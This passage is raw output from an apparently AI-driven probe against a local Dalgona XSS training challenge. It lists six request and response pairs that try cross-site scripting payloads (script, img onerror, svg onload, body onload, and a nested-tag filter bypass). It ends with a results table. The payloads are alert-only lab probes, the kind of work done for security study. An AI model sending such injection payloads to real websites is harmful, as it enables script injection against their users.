   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                                     ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #4 ---
URL: http://127.0.0.1:32810/page?name=<svg onload=alert('XSS')>
Path: /page?name=<svg onload=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 8ms
request #4 packet (preview):
GET /page?name=<svg onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1098695542.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;svg onload=alert('XSS')&gt; HTTP/1.1").
                                                                              ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #5 ---
URL: http://127.0.0.1:32810/page?name=<body onload=alert('XSS')>
Path: /page?name=<body onload=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 23ms
request #5 packet (preview):
GET /page?name=<body onload=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3446310948.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /page?name=&lt;body onload=alert('XSS')&gt; HTTP/1.1").
                                                                               ^~~~                 
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #6 ---
URL: http://127.0.0.1:32810/page?name=<scr<script>ipt>alert('XSS')</scr</script>ipt>
Path: /page?name=<scr<script>ipt>alert('XSS')</scr</script>ipt>
HTTPS: false
Status: 200
Size: 1033 bytes
Duration: 4288ms
request #6 packet (preview):
GET /page?name=<scr<script>ipt>alert('XSS')</scr</script>ipt> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1257428797.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:13:22 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="crcript>ipt>alert()scrscript>ipt>">
                </form>
            </div>
        </div>
    </html>

Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="crcript>ipt>alert()scrscript>ipt>">
  24 |                 </form>
  25 |             </div>


=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=<script>alert('XSS')</script> | 200 | 1020 | 2199ms | 
2 | /page?name=<ScRiPt>alert('XSS')</ScRiPt> | 200 | 1020 | 2223ms | 
3 | /page?name=<img src=x onerror=alert('XSS')> | 0 | 0 | 19ms | 
4 | /page?name=<svg onload=alert('XSS')> | 0 | 0 | 8ms | 
5 | /page?name=<body onload=alert('XSS')> | 0 | 0 | 23ms | 
6 | /page?name=<scr<script>ipt>alert('XSS')</scr</script>ipt> | 200 | 1033 | 4288ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[0:3 200:3]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/13_session_20261130_67b98/task_react-http12700132810the_main_goal_i-3MpAV6Mp/tool_calls/3_do_http_request_xss_payload_probe/manifest.json)
